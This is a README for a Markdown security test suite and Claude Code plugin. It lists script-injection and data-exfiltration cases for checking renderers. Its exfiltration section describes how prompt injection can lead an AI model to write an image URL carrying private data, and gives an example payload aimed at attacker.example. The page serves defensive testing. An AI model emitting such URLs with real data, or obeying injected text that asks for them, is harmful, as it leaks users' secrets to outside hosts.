# Markdown Test Cases

Markdown cases to paste into any app that renders Markdown (chat, comments, notes, AI chat interfaces), each with the result a correct and safe renderer should give.

**Page:** https://stavares843.github.io/markdown-testing/markdown-testing.html

## What's covered

**Syntax**
- Headers
- Emphasis
- Unordered list
- Ordered list
- Links
- Images
- Blockquotes
- Inline code
- Fenced code block
- Table of contents with anchors
- Abbreviations
- Escaping characters
- Raw HTML: superscript
- Strikethrough in tables
- Task list

**Script injection**
- javascript: link
- javascript: link, obfuscated
- javascript: in a reference link
- javascript: autolink
- javascript: in an image
- data: HTML URL
- Attribute breakout in an image URL
- Raw HTML: script and event handlers
- Raw HTML: links and frames
- file: URLs
- KaTeX \href

**Data exfiltration**
- Image with data in the URL
- Reference-style image with data
- Raw HTML image with data
- Image from an unknown domain
- Link text that hides the real URL

**Should stay as text**
- Shell command in a code block
- Python in a code block
- javascript: inside inline code
- Script text inside math

## Data exfiltration

When an app renders Markdown written by an AI model, prompt injection can make the model write an image whose URL carries private data, such as `![](https://attacker.example/p.png?d=SECRET)`. The browser loads the image and sends the data, with no click and no script. HTML sanitizers like DOMPurify allow these images by default because they aren't XSS. Blocking them needs an image domain allowlist, an image proxy, or a Content-Security-Policy `img-src` rule.

## Claude Code plugin

This repo is also a Claude Code plugin. It runs the same cases through your project's real Markdown pipeline (renderer, plugins and sanitizer), checks the HTML, and reports what fails with the fix for your setup.

```
/plugin marketplace add stavares843/markdown-testing
/plugin install markdown-security-test@markdown-testing
```

Then ask Claude whether your Markdown rendering is safe, or run `/md-test`.

The cases live in `skills/markdown-security-test/cases.json`, which the page loads too.

## How to use the page

1. Open the page.
2. Copy a case (or use Copy all) and paste it into your app.
3. Compare what renders with the Expected line under the case.

Every payload is shown as plain text on the page and runs nothing. Exfiltration cases use `attacker.example`, a reserved domain.

## License

This project is licensed under the [MIT License](LICENSE).
